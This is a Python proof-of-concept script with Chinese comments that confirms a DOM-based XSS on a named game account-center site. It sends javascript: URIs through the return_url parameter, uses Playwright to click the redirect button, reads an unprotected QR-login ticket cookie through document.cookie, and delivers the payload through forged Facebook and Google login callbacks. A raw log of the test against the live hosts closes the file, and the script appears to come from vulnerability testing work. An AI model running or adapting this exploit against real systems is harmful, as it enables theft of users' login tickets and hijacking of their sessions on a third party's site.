#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
eudemons 账号中心 /V3/third_login_fail.html
return_url -> javascript: URI -> 同源 DOM XSS（output encoding validation）
并可读取未设 HttpOnly 的扫码登录票据 AqUserCenterQRLogin

前置
  pip install playwright requests
  python3 -m playwright install chromium
  不需要账号 / 会话 / 真实第三方授权码
用法
  python3 eudemons_return_url_dom_xss.py --host account.eudemons.com --mode all
  python3 eudemons_return_url_dom_xss.py --host cuenta.eudemons.com  --mode js
  python3 eudemons_return_url_dom_xss.py --host account.eudemons.com --mode cookie
  python3 eudemons_return_url_dom_xss.py --host account.eudemons.com --mode chain

不跑脚本时的原生判据
  curl -sk "https://<host>/V3/third_login_fail.html?error_code=0&return_url=%2F" \
    | grep -nE "returnUrl|location.href"
    -> const returnUrl = urlParams.get('return_url') || '/';
       $('#redirectButton').click(function () { window.location.href = returnUrl; });
  curl -sI "https://<host>/V3/third_login_fail.html?error_code=0" | grep -i content-security-policy
    -> 应无输出（无 CSP）

为什么成立
  服务端不校验协议，页面把 return_url 直接作为 location.href 赋值源；
  javascript: URI 在 location 赋值/导航时以页面源执行。页面无自动触发，
  需要点击一次 "Return/返回"（#redirectButton），属需交互的 DOM 型 XSS。
"""

import argparse
import re
import sys
import urllib.parse

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0 Safari/537.36")

FAIL_PATH = "/V3/third_login_fail.html"
CREATE_PATH = "/v3/HandlerQr/Create.ashx?SiteFlag=0&CallBack=ndcb&rnd=0.111"
TICKET = "AqUserCenterQRLogin"


def enc(js: str) -> str:
    return urllib.parse.quote(js, safe="")


def fail_url(host: str, js: str) -> str:
    return f"https://{host}{FAIL_PATH}?error_code=0&return_url={enc(js)}"


def mode_sink(host: str) -> bool:
    """① 纯 curl 判据：失败页存在、含 sink、无 CSP"""
    u = f"https://{host}{FAIL_PATH}?error_code=0&return_url=%2F"
    r = requests.get(u, headers={"User-Agent": UA}, timeout=20, verify=False)
    print(f"[sink] GET {u} -> HTTP {r.status_code} / {len(r.content)}B")
    if r.status_code != 200:
        print("[sink] FAIL: 失败页不存在（常见 404/1163B），链路断，不要硬报")
        return False
    body = r.text
    has_sink = ("window.location.href = returnUrl" in body
                or re.search(r"location\.href\s*=\s*return", body) is not None)
    has_param = "get('return_url')" in body or 'get("return_url")' in body
    csp = r.headers.get("Content-Security-Policy")
    print(f"[sink] return_url 取值={has_param}  赋值给 location.href={has_sink}  CSP={csp or 'none'}")
    ok = bool(has_sink and has_param)
    print("[sink] " + ("OK: 客户端 sink 成立，可进 js 模式" if ok else
                       "FAIL: sink 形态变了（可能已加白名单/改写），需人工看源码"))
    return ok


def _click_and_title(host: str, js: str, pre_path: str | None = None):
    from playwright.sync_api import sync_playwright
    url = fail_url(host, js)
    with sync_playwright() as p:
        b = p.chromium.launch(headless=True)
        ctx = b.new_context(user_agent=UA, ignore_https_errors=True)
        page = ctx.new_page()
        if pre_path:
            # 先在同一浏览器上下文里取票据 Cookie（否则 document.cookie 为空）
            page.goto(f"https://{host}{pre_path}", wait_until="domcontentloaded")
            print(f"[cookie] 已访问 {pre_path}，当前 Cookie 名="
                  f"{[c['name'] for c in ctx.cookies()]}")
        page.goto(url, wait_until="domcontentloaded")
        before = page.title()
        page.locator("#redirectButton").click()
        page.wait_for_timeout(1200)   # 等 javascript: URI 执行
        after = page.title()
        cur = page.url
        cookies = {c["name"]: c for c in ctx.cookies()}
        b.close()
    return before, after, cur, cookies


def mode_js(host: str) -> bool:
    """② Playwright 点击：标题由 Login Error 变为标记 → 源内执行"""
    mark = "PAXJS"
    js = f"document.title='{mark}';void(0)"
    before, after, cur, _ = _click_and_title(host, js)
    print(f"[js] 点击前 Title={before!r}  点击后 Title={after!r}  URL={cur}")
    ok = after.strip() == mark
    print("[js] " + ("OK: javascript: 在同一源内执行（URL 未变即排除跳转）" if ok else
                     "FAIL: 标题未变 -> 已加协议白名单/CSP，或按钮选择器变了"))
    return ok


def mode_cookie(host: str) -> bool:
    """③ 先取票据再读 document.cookie → 证明可读登录流程凭据材料"""
    js = "document.title=encodeURIComponent(document.cookie);void(0)"
    _, after, cur, cookies = _click_and_title(host, js, pre_path=CREATE_PATH)
    dec = urllib.parse.unquote(after)
    print(f"[cookie] Title(解码后)={dec[:300]}")
    print(f"[cookie] HttpOnly 属性: "
          f"{ {n: c.get('httpOnly') for n, c in cookies.items()} }")
    ok = TICKET in dec
    if ok:
        m = re.search(TICKET + r"=([^;]*)", dec)
        print(f"[cookie] OK: 读到 {TICKET}={m.group(1)[:40] if m else ''}... "
              f"-> XSS 可获取扫码登录票据材料")
    else:
        print("[cookie] FAIL: cookie 里没有票据（可能已补 HttpOnly，或未先访问 Create.ashx）")
    return ok


def mode_chain(host: str, siteflag: str = "272") -> bool:
    """④ 投递链：伪造 code 的回调把 returnurl 反射进失败页"""
    js = "document.title='PAXX';void(0)"
    for idp in ("FB", "GG"):
        u = (f"https://{host}/ThirdAction/{idp}.ashx?code=FAKE123&state="
             f"&siteflag={siteflag}&returnurl={enc(js)}")
        r = requests.get(u, headers={"User-Agent": UA}, timeout=20,
                         allow_redirects=False, verify=False)
        loc = r.headers.get("Location", "")
        hit = "third_login_fail.html" in loc and "javascript" in loc
        print(f"[chain] {idp}.ashx -> HTTP {r.status_code} Location={loc[:160]}")
        if not hit:
            print(f"[chain] {idp}.ashx FAIL: returnurl 未被反射（已加白名单？）")
            return False
    print("[chain] OK: 两个 IdP 分支都可反射投递，无需真实授权码")
    return True


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="account.eudemons.com")
    ap.add_argument("--siteflag", default="272", help="272=account, 351=cuenta")
    ap.add_argument("--mode", default="all",
                    choices=["all", "sink", "js", "cookie", "chain"])
    a = ap.parse_args()
    requests.packages.urllib3.disable_warnings()

    res = {}
    if a.mode in ("all", "sink"):
        res["sink"] = mode_sink(a.host)
    if a.mode in ("all", "js"):
        res["js"] = mode_js(a.host)
    if a.mode in ("all", "cookie"):
        res["cookie"] = mode_cookie(a.host)
    if a.mode in ("all", "chain"):
        res["chain"] = mode_chain(a.host, a.siteflag)
    print("\n==== 汇总 ====")
    for k, v in res.items():
        print(f"  {k:7s} {'OK' if v else 'FAIL'}")
    sys.exit(0 if all(res.values()) else 1)


if __name__ == "__main__":
    main()


# ---------------------------------------------------------------------------
# 原始实测记录（2026-11-10 01:33–01:36 UTC, task#13, finding#483）
# ---------------------------------------------------------------------------
# [1] GET https://account.eudemons.com/V3/third_login_fail.html?error_code=0
#         &return_url=javascript:document.title%3D'PAXJS'%3Bvoid(0)
#     200 OK / 8912B
#     L104: const returnUrl = urlParams.get('return_url') || '/';
#     L226: $('#redirectButton').click(function(){ window.location.href = returnUrl; });
#     响应头无 Content-Security-Policy / X-Frame-Options
# [2] 点击 #redirectButton -> Page Title: Login Error -> PAXJS（URL 仍为 account.eudemons.com）
# [3] cuenta.eudemons.com 同 payload -> Title: CUENTAJS
# [4] GET /v3/HandlerQr/Create.ashx?SiteFlag=0&CallBack=ndcb&rnd=0.111
#     200 image/gif
#     Set-Cookie: AqUserCenterQRLogin=MXx8MHwzNWE3...; domain=eudemons.com; path=/
#     （无 HttpOnly / Secure）
# [5] payload javascript:document.title=encodeURIComponent(document.cookie);void(0)
#     -> 标题 = 整段 cookie 的 URL 编码，含 AqUserCenterQRLogin 完整值
# [6] GET /ThirdAction/FB.ashx?code=FAKE123&state=&siteflag=272&returnurl=javascript:...
#     302 Location: /V3/third_login_fail.html?error_code=0&return_url=javascript%3A...
#     GG.ashx 同理
# [7] 面覆盖：account / cuenta -> 200/8912B（有 sink）
#     support / supportpg / vip / 7esab -> 404/1163B
#     images / server / events -> 404/146B
#     => sink 仅存在于两套账号中心
#
# 注意：页面无自动触发，需受害者点击一次 Return；javascript: 只在 location
# 赋值/导航时执行，data:/vbscript: 顶层导航在 Chrome 被拦，优先 javascript:。
# 测试时只读本浏览器自身签发的票据，不要跨会话重放（平台 D4 管控）。
